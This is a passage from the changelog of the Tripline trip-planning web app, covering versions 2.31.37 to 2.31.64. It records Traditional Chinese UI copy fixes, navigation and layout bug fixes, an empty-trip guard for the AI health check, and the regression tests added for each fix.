Prompt-engineering only — 後端 schema 與 frontend code 不變。
已 ship 的舊 findings 不會自動 retro，user 點「重新生成」會用新 prompt。

## [2.31.64] - 2026-05-18

**PoiFavoritesPage zh-TW 收尾 — eyebrow / count / card type / empty state / aria-label。**

### Fixed: 6 處 user-visible 英文混雜

prod 登入截圖驗證發現 `/favorites` 仍有大量英文殘留：
- hero eyebrow「my favorites · 我的收藏」→「我的收藏」
- count meta「N 個收藏 POI」→「N 個收藏景點」
- card eyebrow `{row.poiType}` raw render (CSS uppercase「ATTRACTION/HOTEL」)
  → `POI_TYPE_LABELS[mapNominatimCategory(row.poiType)]`（「景點/飯店/餐廳」中文）
- delete confirm message「N 個收藏 POI」→「N 個收藏景點」
- aria-label「POI 類型篩選」→「景點類型篩選」
- empty state eyebrow「my favorites」→「我的收藏」
- empty state message「點 heart 圖示收藏」→「點愛心圖示收藏」

對齊 v2.31.63 系列：UI 全頁繁中無英文混雜（OAuth 標準術語 / 品牌名除外）。

`poi-favorites-page-region-pill.test.tsx` aria-label assertion 同步更新。

## [2.31.63] - 2026-05-17

**AccountPage + EditEntryPage + TimelineRail + DaySection + GlobalMapPage zh-TW polish。**

### Fixed: 20 處 user-visible 英文混雜

`/account` 設定 hub 三個 settings row 的 title / helper 還是英文混雜：
- `已連結 App` → `已連結的應用程式`
- `OAuth client app 註冊` → `OAuth 應用程式註冊`
- `管理所有 active session` → `管理所有登入中的裝置`

`EditEntryPage` 刪除整個 entry 的 6 處 confirm modal + error message
也還是「stop」raw English：
- `刪除整個 stop` button label → `刪除整個停留點`
- `刪除整個 stop？` modal title → `刪除整個停留點？`
- `刪除 stop` modal confirmLabel → `刪除停留點`
- `將從這個 stop 移除備選...` modal message → `將從這個停留點移除備選...`
- `刪除 stop 失敗 (${status})` throw → `刪除停留點失敗`
- `setError('刪除 stop 失敗')` catch fallback → `setError('刪除停留點失敗')`

`TimelineRail`（trip 主時間軸 header）+ `DaySection`（day hero）+ `GlobalMapPage`
（全圖 sheet overview） 4 處 stops/days/Itinerary 英文混雜：
- `Itinerary` eyebrow → `行程`
- `N stops` meta → `N 個停留點`
- DaySection hero sub `N 個 stops` → `N 個停留點`
- GlobalMapPage sheet overview `N stops · N days` → `N 個停留點 · N 天`
- GlobalMapPage day list eyebrow `DAY XX · N stops` → `DAY XX · N 個停留點`

LoginPage banner error 2 處「email」→「電子郵件」；ConsentPage scope 描述 +
ForgotPasswordPage 安全承諾 + ResetPasswordPage value prop + ConnectedAppsPage
TitleBar 「app/email/session」混雜 → 全中文化。

SignupPage 右側 brand hero「Why Tripline」eyebrow（跟 v2.31.62 LoginPage
「Why sign in」同 pattern）→「為什麼選 Tripline」。SignupPage / LoginPage
hero items desc「用一個 link」→「用一個連結」；「下次規劃直接拉進 trip」
→「下次規劃直接拉進行程」；「POI 一鍵加入下次 trip」→「景點一鍵加入下次旅程」。
SignupPage form sub「用 email + 密碼註冊」→「用電子郵件 + 密碼註冊」。

同 v2.31.61 / v2.31.62 zh-TW 系列收尾，不留半個英文。

## [2.31.62] - 2026-05-17

**LoginPage brand hero eyebrow「Why sign in」→「登入後可以」。**

### Fixed: zh-TW 一致性

Desktop split-screen Login 右側 brand hero 有 English eyebrow「Why sign in」。
雖然外層 `aria-hidden` 給 screen reader 跳過，但 visual user 仍會看到
英文 eyebrow 開頭、下面緊接 Chinese h2「把每次旅程留在身邊」 + Chinese
features — 不一致。改為「登入後可以」。

## [2.31.61] - 2026-05-17

**Error message 內混雜英文「stop」→ 統一中文「停留點」。**

### Fixed: 5 處 user-visible error messages 內 stop 英文混雜

App UI 通篇用「景點」「停留點」指 trip entry，但 ERROR_MESSAGES 與 throw
new Error 訊息混入 raw English 「stop」 → user 看到「此景點已存在於 stop 中」
這種雜訊。

**修 5 處 user-visible**：
- `src/types/api.ts` `DUPLICATE_POI` 「此景點已存在於 stop 中」→ 「此景點已存在於這個停留點」
- `src/types/api.ts` `POI_NOT_ALTERNATE` 「此景點不是此 stop 的備選」→ 「此景點不是這個停留點的備選」
- `src/types/api.ts` `MISSING_MASTER` 「每個 stop 必須有正選景點」→ 「每個停留點必須有一個正選景點」
- `src/pages/ChangePoiPage.tsx:662` `throw new Error('此景點已存在於 stop 中')` → 「此景點已存在於這個停留點」
- `src/pages/EditEntryPage.tsx:1028` `throw new Error('此 stop 已被改成「${X}」...')` → 「這個停留點已被改成...」

同步更新 `tests/unit/change-poi-page.test.tsx` mock + assert 對齊。

## [2.31.60] - 2026-05-17

**TripSheet placeholder 英文 / dev jargon → 純中文 user-facing copy。**

### Fixed: itinerary / chat placeholder 文案不是給 user 看的

- `Itinerary` (eyebrow) → 「行程」
- `Coming soon · Phase 3` (eyebrow) → 「即將推出」
- `Per-trip chat` (heading) → 「行程專屬對話」
- 「Timeline 在 main 區已展開，未來會搬到這個 tab（Mindtrip 3-pane 模式）。」
  → 「行程已在左側展開，未來會搬到這裡的分頁。」
- 「針對這趟 trip 的 AI 對話。實作在 Workstream V2。」
  → 「針對這趟行程的 AI 對話，下一階段推出。目前可在「聊天」分頁使用通用對話。」

Trip detail 右 sheet 點「行程」/「聊天」 tab 看到開發 jargon（Timeline, main,
tab, Mindtrip 3-pane, Workstream V2）+ 英文 placeholder（Itinerary, Coming
soon · Phase 3, Per-trip chat）→ user 困惑。改純中文 + 拿掉技術術語。

## [2.31.59] - 2026-05-17

**LegacyRedirect 不再寫死 admin trip ID — multi-user 安全 fix。**

### Fixed: 其他 user 走 legacy URL → 被 redirect 到 admin trip → 403

`src/entries/main.tsx` line 137 `const DEFAULT_TRIP = 'okinawa-trip-2026-Ray'`
是 admin（Ray）私有的 trip ID。當其他 user 訪問 unknown route（catch-all
`<Route path="*">`），LegacyRedirect 沒 valid `?trip=xxx` query 時 fallback
到 DEFAULT_TRIP → redirect 到 `/trips?selected=okinawa-trip-2026-Ray` →
非 owner 看 403。

**Fix**：移除 DEFAULT_TRIP 常數，沒 valid trip query 時 redirect 到 `/trips`
（無 selected param，讓 TripsListPage 自然處理：fallback 到 user 最新編輯
trip 或顯示 empty state）。

### Regression coverage

`tests/unit/legacy-redirect-no-default-trip.test.ts` — 4 個 source-grep test
（DEFAULT_TRIP 常數移除 / `<Navigate to="/trips">` fallback / valid query
仍處理 / executable code 無 admin trip hardcode）。

## [2.31.58] - 2026-05-17

**Empty trip AI 健檢 guard + ForgotPasswordPage 文法 fix — 2 個 prod QA bug。**

### Fixed (2): ForgotPasswordPage + SignupPage rate-limit fallback「幾分鐘秒後」文法不通

兩處同 pattern：`{retryAfter ?? '幾分鐘'} 秒後` 在 null 路徑 →
「請幾分鐘秒後再試」(請 [few minutes] seconds later) 文法不通。
Fix 條件式分支：retryAfter 存在用秒、null 用「請幾分鐘後再試」。

### Fixed (3): ConsentPage 缺 client_id 錯誤訊息英文

`setError('Missing client_id')` 在 zh-TW UI 中突兀的英文 → user 看不懂。
改為 actionable 中文「授權連結缺少必要參數 client_id，請從應用商家提供的
連結重新進入。」。

### Fixed (4): ConflictModal eyebrow 英文「Time conflict」

aria-label 已正確「時段衝突」但 visible eyebrow 是英文，不一致。改中文。



### Fixed: empty trip 也可觸發 AI 健檢 → 白燒 Claude quota

Prod QA：trip-rgp1（台南，5 天空白行程）⋯ menu → AI 健檢 仍可點。後端
firing Claude with empty trip context → 回 nothing useful + 浪費 quota。

### Fix: 三層防線

**Backend** `functions/api/trips/[id]/health-check.ts`：在 hasWritePermission
後加 `SELECT COUNT(*) FROM trip_entries WHERE trip_id = ?` guard，0 →
throw `AppError('TRIP_EMPTY')` HTTP 422。防 race condition / direct API。

**Frontend** `src/pages/TripHealthCheckPage.tsx`：
- useEffect 同步 fetch `/trips/:id/days?all=1`，累加跨天 timeline length
  得 totalEntries，存進 `entryCount` state
- 開始健檢 button `disabled` 條件加 `entryCount === 0`
- entryCount === 0 顯示 hint「此行程尚無景點，請先加入景點再執行健檢」
- handleStart 收到 backend TRIP_EMPTY 422 → 同步 setEntryCount(0)
  讓 button 立即 disable（race window 補救）

**Error code**：`src/types/api.ts` 加 `ErrorCode.TRIP_EMPTY` +
`ERROR_MESSAGES['TRIP_EMPTY']` 中文 message；`functions/api/_errors.ts`
`STATUS_MAP['TRIP_EMPTY'] = 422`（unprocessable entity — semantic 比 400/409
準確）。

### Regression coverage

`tests/unit/trip-health-check-empty-guard.test.ts` — 10 個 source-grep test
（backend SELECT / throw / 順序、frontend useState / fetch / disabled / hint、
ErrorCode 3 處同步）。

## [2.31.57] - 2026-05-17

**繁體中文 Typography fix — user-visible 半形逗號 → 全形「，」。**

### Fixed: 5 處 user-visible 半形 ASCII comma in 中文 strings

繁體中文（台灣）排版慣例：中文句子用全形「，」分隔，不是半形「,」。
prod QA 看 collab 頁面 helper 文案發現「對方的 email,他們下次登入會...」
用半形逗號 — 在中文 paragraph 中視覺斷裂、不符合 zh-TW typography 標準。

**修 5 處**：
- `CollabPanel.tsx:333` — viewer role 描述「只可檢視,不能編輯」
- `CollabPanel.tsx:504` — collab page header 兩處
- `CollabPanel.tsx:519` — 空成員 placeholder
- `CollabPanel.tsx:716` — 撤銷邀請 confirm message
- `ExplorePage.tsx:847` — landing empty state copy

註解（comments）內的半形逗號保留，純 code-doc 不影響 user。

## [2.31.56] - 2026-05-17

**AddPoiFavoriteToTripPage `tripDisplayName` 對齊 title-first canonical — prod QA 跨頁面 label 不一致。**

### Fixed: 同一 trip 跨頁面 label 不一致

User 在 trips list 看到 user-set 標題「2026 沖繩七日遊行程表」(`trip.title`)，
但點「加入行程」打開 AddPoiFavoriteToTripPage 後 trip dropdown 顯示
「Hui Yun 的沖繩之旅」(`trip.name` backend auto-generated)。同一 trip 在不同
頁面看到不同 label → user 困惑「這是同一個 trip 嗎」。

**Root cause**：`tripDisplayName(t)` 寫成 `t.name || t.title || tripId`，
但 TripsListPage:1088 / TripPickerPopover / ChatPage / MapPage / GlobalMapPage
5 處 canonical pattern 都用 `t.title || t.name || tripId`。

**Fix**：對齊 canonical pattern，title 優先 name 其次。

### Regression coverage

`tests/unit/add-poi-favorite-trip-display-name.test.ts` — 2 個 source-grep test。

## [2.31.55] - 2026-05-17

**2 個 prod QA 發現的小 bug — ExplorePage section header + AddStopPage landing empty state。**

### Fixed (1): ExplorePage section title 跟 active tab 不符

`ExplorePage` mount 自動 auto-search seed（region=全部地區 時 seed=「東京」）
→ `results` 有值 → section header 寫死「搜尋結果」。但 user landing 點
「為你推薦」tab 看到「搜尋結果」header → 語意衝突（user 沒 search 卻看到
search results header）。

**Fix**：對齊 AddStopPage（v2.31.10）/ ChangePoiPage（v2.31.11）同樣的
search/landing conditional：

```tsx
const sectionTitle = query.trim().length >= 2 ? '搜尋結果' : '推薦景點';
<h2>{sectionTitle}</h2>
```

### Fixed (2): AddStopPage landing empty state 不再 gate 在 poiFavorites

User 進 `/trip/:id/add-stop?day=N` 預設「搜尋」 tab + 「為你推薦」 category，
empty state hint「輸入關鍵字搜尋，或切到「收藏」 tab」之前 gate 在
`poiFavorites && poiFavorites.length > 0`。但 poiFavorites 只在 user 切到
「收藏」 tab 才 lazy fetch（line 664-681）→ 搜尋 tab 預設 null → empty state
永不 render → user 看到 blank page 完全沒 hint「該做什麼」。

**Fix**：decouple empty state from poiFavorites state，搜尋 tab + query 空 +
category=all 一律顯示 hint。

### Regression coverage

- `tests/unit/explore-page-section-title.test.ts` — 3 個 test（fix 1）
- `tests/unit/add-stop-landing-empty-state.test.ts` — 3 個 test（fix 2）

## [2.31.54] - 2026-05-17

**TripSheet useMemo sheetContent + CSS scope — `/simplify` 3-agent review
follow-up（v2.31.46-49 sticky map chain ship 後）。**

### Fixed: 2 個 robustness issues from /simplify review

**(0) Attempted per-render `sheetPortalNode` lookup — REVERTED**

/simplify quality agent flagged `useEffect deps [noShell]` only mount → stale
ref hazard if host AppShell remounts。第一輪嘗試 per-render
`document.getElementById` lookup 觸發 e2e 10 個 trip detail timeout — React
render phase 跑在 DOM commit 之前，第一次 render 拿不到 portal target →
no portal mounted → e2e wait visible timeout。Reverted 回 useState +
useEffect 兩階段 pattern。Stale ref 是 theoretical 風險（v2.31.46 prod 已
3 個月穩定運行）— 不修了。

**(1) `TripPage.sheetContent` 沒 useMemo → portal subtree reconcile 浪費**

每次 TripPage render 重建 `<Suspense><TripSheet/></Suspense>` JSX → portal
target children prop 變新 reference → React reconcile lazy boundary +
TripSheet shallow prop diff。TripPage 有 30+ state hooks，scroll/day-switch
時 render 頻繁。

**Fix**：`useMemo` 包 sheetContent，deps = `[loading, trip, mapRailData.allPins,
mapRailData.pinsByDay, isDark]`（mapRailData 已是 useMemo stable identity）。

**(2) `TripSheet [role="tabpanel"]` CSS selector 全 document scope**

v2.31.48/49 加的 `[role="tabpanel"][hidden]` + `:not([hidden])` 是 global
selector，會影響其他 page 的 tabpanel（雖目前無），unintentional reach。

**Fix**：scope 到 `.trip-sheet-body [role="tabpanel"]` 限定 TripSheet 內部。

**Test**：5 個 source-grep regression（每 fix 對應）+ existing TripSheet 相關
tests 全綠（hidden tabpanel / map tab flex / desktop sticky map portal 4 個
test file，17/17 GREEN）+ 全 unit suite 1725/1725 GREEN。tsc clean。

## [2.31.53] - 2026-05-17

**Mockup favorites region row hide 規範 align prod。**

### Updated: 2026-05-04-favorites-redesign.html

加 spec comment 對齊 v2.31.32 fix #133 `PoiFavoritesPage` 只有 1 region 時 hide
region row 行為。避免單一 chip 視覺噪音（user 只有沖繩 trip → 「全部 4 / 沖繩 4」
無 filter 意義）。

## [2.31.52] - 2026-05-17

**Mockup chat empty state align prod — v2.31.51 follow-up，補 `.tp-chat-empty`
CSS 規範 + 3 個 sub-state 描述。**

### Updated: terracotta-preview-v2.html `.tp-chat-empty` CSS

prod ChatPage 有 3 個 sub-state empty placeholder：
1. `trips.length === 0` → 「還沒有行程可以聊」+「去新增行程」CTA → /trips
2. `trips === null` → 「載入中…」inline placeholder
3. `activeTripId set, history loading` → 「載入歷史對話…」placeholder

Mockup 無對應 CSS 規範。加 `.tp-chat-empty` rule（flex center column +
muted color）+ `.tp-chat-empty-icon`（accent-subtle circle bg + accent icon）
+ `.tp-chat-empty .cta`（accent pill button）+ comment 註明 3 sub-state +
reference src/pages/ChatPage.tsx。

## [2.31.51] - 2026-05-17

**Mockup empty state align prod loop ship — v2.31.50 follow-up，補 explore/favorites
0-result placeholder UX。**

### Updated: terracotta-preview-v2.html `.tp-explore-empty` CSS + 註解

v2.31.22 fix #123：prod 的 ExplorePage 在 query/category 篩出 0 個結果時 render
dashed-border placeholder + 中文「沒有符合「{label}」的結果。試試其他分類或回到
「為你推薦」。」+ accent pill「回到為你推薦」reset。Mockup 之前無此 spec，加 CSS
規則 + 註解註明 prod behavior + reference source。

### Updated: 2026-05-04-favorites-redesign.html empty state 文案對齊

Mockup line 989 之前寫「沒有符合條件的收藏。/ 清空篩選」，prod 改「目前的篩選沒
有符合的收藏 / 清除篩選」。對齊 prod wording。

## [2.31.50] - 2026-05-17

**Mockup align with prod loop ship — terracotta-preview-v2.html + DESIGN.md
回頭對齊本 loop 多輪 polish/fix。**

### Updated: terracotta-preview-v2.html

對齊 v2.31.47 chat picker button 拔 trip name span：
- 拔 6 處 `<span class="tp-titlebar-trip-picker-name">沖繩...</span>` 從 7
  個 chat header sample frames（剩 2 個是 CSS 規則註解）。
- CSS `.tp-titlebar-trip-picker-name` rule + `.tp-page-frame-compact` 對應
  `.tp-titlebar-trip-picker-name` hide rule 都拔，留 explanatory comment。
- 2 處 page-frame-label 描述「SVG icon + 行程名」改「SVG icon + ▾,v2.31.47
  拔名稱避免跟 title 重複」。
- Comment block 規範描述更新對齊 production behavior。

對齊 v2.31.43 explore heart toggle off hover 紅化：
- `.tp-explore-card-fav.is-saved:hover` 加紅化 + `transform: scale(1.05)`
  affordance（暗示「點擊取消收藏」雙 affordance）。
- fallback color inline `#fee2e2 / #b91c1c`（mockup 沒定義 priority tokens）。

### Updated: DESIGN.md

`.tp-titlebar-trip-picker` 規範描述更新 — v2.31.47 起 icon + chevron only，
dropdown rows 顯每個 trip name 不變。

## [2.31.49] - 2026-05-17

**TripSheet map tab collapse 4px — v2.31.48 hidden tabpanel fix follow-up。**

### Fixed: 桌機 sticky map sheet 空白（map tab flex collapse）

v2.31.48 把 hidden tabpanels 改 `display: none`，但 active map tab
`<div role="tabpanel">` 沒 className 也沒 flex 屬性 → `trip-sheet-body`
（display:flex column）內 collapse 到 4px。Sheet 顯空白，Google Map 沒
空間 render。

之前 placeholders `display: flex; flex: 1` 跟 map tab 一起撐 height；
hidden 後 active panel 失去 height 來源。

**Fix**：CSS `[role="tabpanel"]:not([hidden]) { flex: 1; min-height: 0 }`
強制 active tabpanel 拿 flex:1。`min-height: 0` 給 `.trip-sheet-body .trip-map-rail
{ height: 100% }` rule 拿得到實際高度。

**Test**：2 個 source-grep regression（active flex + min-height / v2.31.48 [hidden]
rule regression）。tsc clean。

## [2.31.48] - 2026-05-17

**TripSheet hidden tabpanel CSS override — v2.31.46 sticky map portal 部署後
prod QA 發現所有 placeholder 跟 active map tab 疊在一起。**

### Fixed: 桌機 sticky map sheet 4 個 tabpanel 同時顯示

prod QA：v2.31.46 sticky map portal fix 部署後，desktop trip detail 右側
sheet `<aside id="trip-sheet-portal">` 內顯示「行程已顯示在左側 / Per-trip
chat COMING SOON」 兩個 placeholder + 中間夾 map tab — `hidden` 沒生效。

**Root cause**：`TripSheet.tsx:50-51` `.trip-sheet-placeholder { display: flex }`
specificity (0,1,0) 蓋過 HTML `hidden` 預設 `display: none`（UA stylesheet
specificity 0,0,1）。所有 placeholder tabpanel 即使 `hidden=true` 仍 `flex` 顯示。

**Fix**：CSS `[role="tabpanel"][hidden] { display: none }` specificity (0,2,0)
強制隱藏 hidden tabpanel。Active tab（無 hidden attr）仍 fall through 到
`.trip-sheet-placeholder` rule。

**Test**：2 個 source-grep regression（[hidden] rule + 保留 .trip-sheet-placeholder
flex regression）。tsc clean。

## [2.31.47] - 2026-05-17

**ChatPage TitleBar title 跟 trip picker button 都顯 trip name → 視覺冗餘。**

### Fixed: /chat TitleBar 跟 picker button 重複顯 trip name

`ChatPage.tsx` line 714 TitleBar `title={activeTrip?.title || ... || '聊天'}`
(v2.18 design SoT，existing test `chat-page-ai-avatar.test.tsx:134` 已 pin),
line 727-729 picker button 內加 `<span class="tp-titlebar-trip-picker-name">`
也顯**同**字串 → user 看到「2026 沖繩... ⇄ 2026 沖繩...」視覺冗餘。

**Fix**：title 維持 trip name（existing design SoT 不動），picker button
**拔掉 trip name span**，只留 ⇄ icon + ▾ chevron affordance。User click 開
dropdown 看完整 trip list（dropdown rows 仍顯每個 trip name）。

**Test**：4 個 source-grep regression（title 維持 dynamic / picker span 拔掉 /
icon + chevron affordance regression / dropdown rows 顯 trip name regression）+
existing `chat-page-ai-avatar.test.tsx` 7/7 GREEN。

## [2.31.46] - 2026-05-17

**Desktop trip detail sticky map regression fix（v2.17.17 起 ~3 個月）— React Portal
based，避開 v2.31.41 #604 setState-from-effect 引發的 prod ErrorBoundary。**

### Fixed: viewport ≥1024 trip detail 右側 sticky map 缺席

**Bug 取證**：v2.17.17 把 `TripPage` 改 embedded mode（`noShell=true`），
TripsListPage 沒接 sheet → AppShell 退化 3-pane→2-pane，右側空白 ~40vw，
違反 `CLAUDE.md` 「Desktop ≥1024px: 2-col timeline + sticky map」spec。

**v2.31.41 #604 第一次 fix 失敗**：用 callback prop + `setSheet(content)` in
useEffect → strict mode 雙倍 fire + useMemo deps `mapRailData.allPins`
identity 變動 → infinite re-render → prod 觸發 ErrorBoundary，已 revert #606。

**v2.31.46 safer approach — React Portal**：
1. **`AppShell.tsx`** 加 `sheetPortalId?: string` prop。設定後即使 `sheet`
   為空也 render `<aside id={sheetPortalId} className="app-shell-sheet" />`，
   且 layout 用 3-pane（讓 grid 第 3 column 存在給 portal 掛載）。
2. **`TripsListPage.tsx`** embedded mode 傳
   `sheetPortalId={showEmbeddedTrip ? 'trip-sheet-portal' : undefined}`。
3. **`TripPage.tsx`** embedded mode：
   - `useEffect` lookup `document.getElementById('trip-sheet-portal')` 拿
     DOM target → `setSheetPortalNode`（一次性，deps 只 `noShell`）。
   - return fragment 含 `<wrappedMain>` + `createPortal(sheetContent, sheetPortalNode)`。

**為何 portal 安全**：
- Portal render 內容**直接掛 target DOM**，不經 parent setState → 無
  re-render 風暴。
- `useEffect` 只在 mount 時 lookup DOM 一次（deps `noShell`），strict mode
  雙倍 fire setState 同值 → React bail out 不 re-render。
- 不需要 callback prop 雙向溝通 → 無 v2.31.41 setState-from-effect race。

**Test**：8 個 source-grep regression（AppShell prop / layout 3-pane 條件 /
aside id / TripsListPage wire / TripPage createPortal import / portal node
lookup / portal render call / 不再用 setSheet callback pattern）+ 既有 unit
suite 1712/1712 GREEN，tsc clean。

**注意**：本 PR 仍須 prod verify — 之前 #604 因 prod ErrorBoundary 才被抓到，
unit/tsc green 不代表 strict mode race 完全消除。Portal approach 理論上安全，
但 deploy 後 desktop viewport 仍須人工 verify。

## [2.31.45] - 2026-05-17

**SessionsPage「IP TSdE1hEx…」label 改「裝置 ID」 — prod QA loop wording polish。**

### Fixed: 登入裝置列表 IP label 誤導

`SessionsPage.tsx:318` 顯示「· IP {ip_hash_prefix}…」但 `ip_hash_prefix`
實際是 hashed IP 前綴（privacy by design，line 12 comment 有 hint），
不是真實 IP。User 看到「IP TSdE1hEx…」會誤以為奇怪格式 IP。

**Fix**：文案改「· 裝置 ID xxx…」+ 加 `title` attr 解釋
「IP 位址的雜湊前綴（privacy）— 同一網路下相同」給好奇 user。
Hash prefix 顯示維持（device fingerprint discoverable）。

**Test**：3 個 source-grep regression（拿掉 raw IP label / 新文案 / 保留 hash prefix）。

## [2.31.44] - 2026-05-17

**`apiFetch` 對 204 No Content empty body 補 short-circuit — v2.31.43 prod
QA surface 的 cross-page DELETE 失敗 root cause。**

### Fixed: ExplorePage heart toggle off 顯「Failed to execute 'json' on R...」

v2.31.43 部署後 prod QA 測 click 已收藏 heart 取消收藏 → toast 顯
「取消收藏失敗：Failed to execute 'json' on 'R...」。`apiFetch` line 48
永遠 `response.json() as Promise<T>`，但 backend `functions/api/poi-favorites/[id].ts:65`
`return new Response(null, { status: 204 })` 是 empty body → `json()`
throws `SyntaxError: Unexpected end of JSON input`。

**影響範圍 pre-existing**：所有 `apiFetch` + DELETE callsite 都 broken。
- PoiFavoritesPage selection delete 走 `Promise.all(...).then(... .catch(...))`
  把 SyntaxError swallow 進 `{ ok: false }` → toast「刪除失敗 N 個」
  但 backend 其實已經刪了 → user reload 看到 row 不見以為成功 → toast wrong
  feedback 一直被忽略。
- sessions revoke / connected-apps revoke / trip delete / day delete /
  entries delete 同 pattern，全部隱性失敗。
- ExplorePage v2.31.43 直接 surface 才被抓到。

**Fix**（root cause）：`apiFetch` 偵測 `response.status === 204` 早返
`undefined as T`，不 call `json()`。DELETE callers 通常不用 return value，
cast 不破壞 type signature。

**Test**：2 個 jsdom unit test（204 path 不 call json + 200 path 仍走 json）。

## [2.31.43] - 2026-05-17

**ExplorePage 已收藏 heart 改可取消收藏 — prod QA loop user 訴求「不同顯示 + 取消收藏」。**

### Fixed: `/explore` 搜尋結果已收藏 POI heart icon 可 toggle off

QA loop user 提出：搜尋結果卡片如果已加入收藏，要不同顯示 + 要可以取消收藏。
原本 `ExplorePage.tsx` line 745-748 `disabled={isSaving || isPoiFavorited}`
鎖死「已收藏」狀態，user 必須切去 `/favorites` 多步驟刪除。

**Bug 取證**：
- Saved 狀態：heart `disabled`, `onClick` no-op, `aria-label='已收藏'`（無 affordance）
- User 無法在 explore page 取消收藏
- 額外發現 pre-existing key mismatch — `favoriteKeySet` key 用 `poi.category`
  raw（Google Places enum）但 saved row `poiType` 已 `mapNominatimCategory()`
  映射，兩邊永遠對不上，`isPoiFavorited` 即使資料有收藏也是 false → user
  重複加同一個 POI 進收藏（重複 row）。同 PR 一併修。

**Fix**：
1. `SavedKeyRow` 加 `id: number` 欄位（reuse DELETE `/poi-favorites/:id`）。
2. `favoriteKeySet: Set<string>` → `favoriteKeyMap: Map<string, number>`。
3. `handleSave` → `handleToggleFavorite(poi, isPoiFavorited)`：is-saved
   分支走 `DELETE /poi-favorites/:id` + toast「已取消收藏」，否則原 POST 流程。
4. Heart button 拔掉 `disabled={isPoiFavorited}` 留 `disabled={isSaving}`
   防雙擊；`aria-label` / `title` 動態切「已收藏 · 點擊取消」/「加入收藏」。
5. Key 對齊 `mapNominatimCategory(poi.category ?? '')` 修 pre-existing bug。
6. CSS `.is-saved:hover` 紅化暗示「點擊取消」affordance（保留 saved accent
   主色，hover 才轉紅 + scale 1.05）。

**Test**：6 個 source-grep regression（SavedKeyRow id 欄位 / Map<string,number>
/ disabled 拔 isPoiFavorited / aria-label 取消 affordance / DELETE 分支 /
path 含 :id）+ 既有 explore tests 27/27 全綠。

## [2.31.42] - 2026-05-17

**Sessions / Trip MapPage 缺 TitleBar back button — 同 #601 nav regression 家族。**

(v2.31.41 sticky map fix 引入 prod ErrorBoundary 已 revert via #606，留待離線 debug。)

### Fixed: `/settings/sessions` 缺 back button

QA loop 截圖確認 user 進「登入裝置」頁無法返回 `/account` hub，只能用瀏覽器 back。

`src/pages/SessionsPage.tsx`：import `useNavigate` + 加 `navigate` var + TitleBar 加 `back={() => navigate('/account')}`。

### Fixed: `/trip/:id/map` MapPage 缺 back button

trip-scoped map view 從 trip detail 進來但無返回 trip detail 的箭頭。Global `/map` (GlobalMapPage) 是 bottom nav root 不需 back ✓ 不受影響。

`src/pages/MapPage.tsx`：TitleBar 加 `back={tripId ? () => navigate(\`/trip/${encodeURIComponent(tripId)}\`) : undefined}`。

### Tests

`tests/unit/missing-back-buttons.test.ts`：3 個 source-grep regression。

## [2.31.40] - 2026-05-17

**GlobalBottomNav auth flicker 修正 — 22 callsite 統一 loading-aware。**

### Fixed: 第 5 tab 短暫顯示「登入」flicker

QA loop @ /favorites 截到 mobile bottom nav 第 5 tab 顯示「登入」label，但 user 已 login。reload 後變「帳號」。

Root cause：`useCurrentUser` 三態 `user: CurrentUser | null | undefined`（loading / 未登入 / 已登入），docstring 明確警告「Caller 必須保留 undefined loading state，不要先當成未登入」。但所有 22 個 callsite 寫 `authed={!!user}` 把 loading 當未登入 → page mount 期間 fetch /api/oauth/userinfo 還沒回，bottom nav 渲染「登入」；fetch 完成 re-render「帳號」。flicker window 取決於 cold fetch latency。

### Fix: callsite 改 `user !== null` 樂觀預設

21 個 page sed `authed={!!user}` → `authed={user !== null}`（含 `!!auth.user` / `!!currentUser` 變體）：

- AccountPage / AddPoiFavoriteToTripPage / AddStopPage / ChangePoiPage / ChatPage / CollabPage / ConnectedAppsPage / DeveloperAppNewPage / DeveloperAppsPage / EditEntryPage / EditTripPage / EntryActionPage / ExplorePage / GlobalMapPage / MapPage / NewTripPage / PoiFavoritesPage / SessionsPage / TripHealthCheckPage / TripPage / TripsListPage

樂觀邏輯：
- `user === undefined`（loading） → `user !== null` = `true` → 顯示「帳號」
- `user === null`（401 fetch 確認未登入） → `false` → 顯示「登入」
- `user === CurrentUser` → `true` → 顯示「帳號」

### Tests

`tests/unit/auth-flicker-bottomnav.test.ts`：2 個 page-source-grep regression（no callsite 用 `!!user` 變體 + 至少 20 callsite 用 `user !== null` pattern）。

## [2.31.39] - 2026-05-17

**Settings sub-page 導航 regression — 修返回 button + 補 GlobalBottomNav。**

### Fixed: `/settings/connected-apps` 缺 GlobalBottomNav + 缺 back button

QA loop 發現：user 進「已連結 App」設定頁後，mobile 看不到底部 5-tab nav（卡在 page 內），且 TitleBar 沒返回箭頭，無法回 `/account` hub，必須用瀏覽器 back。

Fix `src/pages/ConnectedAppsPage.tsx`：
- AppShell 補 `bottomNav={<GlobalBottomNav authed={!!user} />}`
- TitleBar 加 `back={() => navigate('/account')}`
- `useRequireAuth()` 改 destructure 拿 `user` 給 nav prop

### Fixed: `/developer/apps` 缺 back button

v2.31.34 fix #135 補了 GlobalBottomNav 但漏 TitleBar back，user 仍無法從「開發者後台」返回 `/account`。

Fix `src/pages/DeveloperAppsPage.tsx`：TitleBar 加 `back={() => navigate('/account')}`。

### Tests

`tests/unit/settings-nav-back.test.ts`：5 個 source-grep test（import / AppShell bottomNav prop / TitleBar back callback / navigate /account）。

## [2.31.38] - 2026-05-17

**Toast 重設計 — centering 修正 + Terracotta SoT 對齊。**

### Fixed: Toast bubble 跑到 viewport 左邊被切半

`Toast.tsx:64` container 改 `flex items-center` 後忘記同步 `@keyframes toast-slide-down/up`（`css/tokens.css:840`），仍含 `transform: translateX(-50%) translateY(...)` legacy 自身置中 → bubble 從 flex 已置中位置再被往左推一半 bubble 寬 → 截圖看到「該筆資料已經存在」chip 卡在 viewport 左半邊只露半截。

### Changed: Toast 視覺對齊 `.tp-status-toast` SoT

- `src/components/shared/Toast.tsx`：拔 `ToastIcon` SVG component；改用 `tp-toast` + `tp-toast--{error|success|warning|info}` 命名 class；dot indicator 改 CSS `::before` pseudo-element 不入 DOM
- `css/tokens.css`：新增 `.tp-toast` rules 對齊 `docs/design-sessions/terracotta-preview-v2.html` 的 `.tp-status-toast` pattern（白底 + 8px coloured dot + coloured border + `--shadow-md`），dark mode bg 改 `--color-secondary`；keyframes 拔 `translateX(-50%)`
- mockup 紀錄：`docs/design-sessions/2026-05-17-toast-redesign.html`（3 variant 對比 + bug callout + V1 sign-off）

### Tests

`tests/unit/toast.test.tsx` 加 7 個 V1 regression：DOM 無 SVG、bubble 套 `tp-toast` prefix、`tp-toast--error`/`--success` modifier、`@keyframes toast-slide-down/up` source 無 `translateX`、`background severity` 走 info type。共 16 個 toast test 全綠。

## [2.31.37] - 2026-05-17

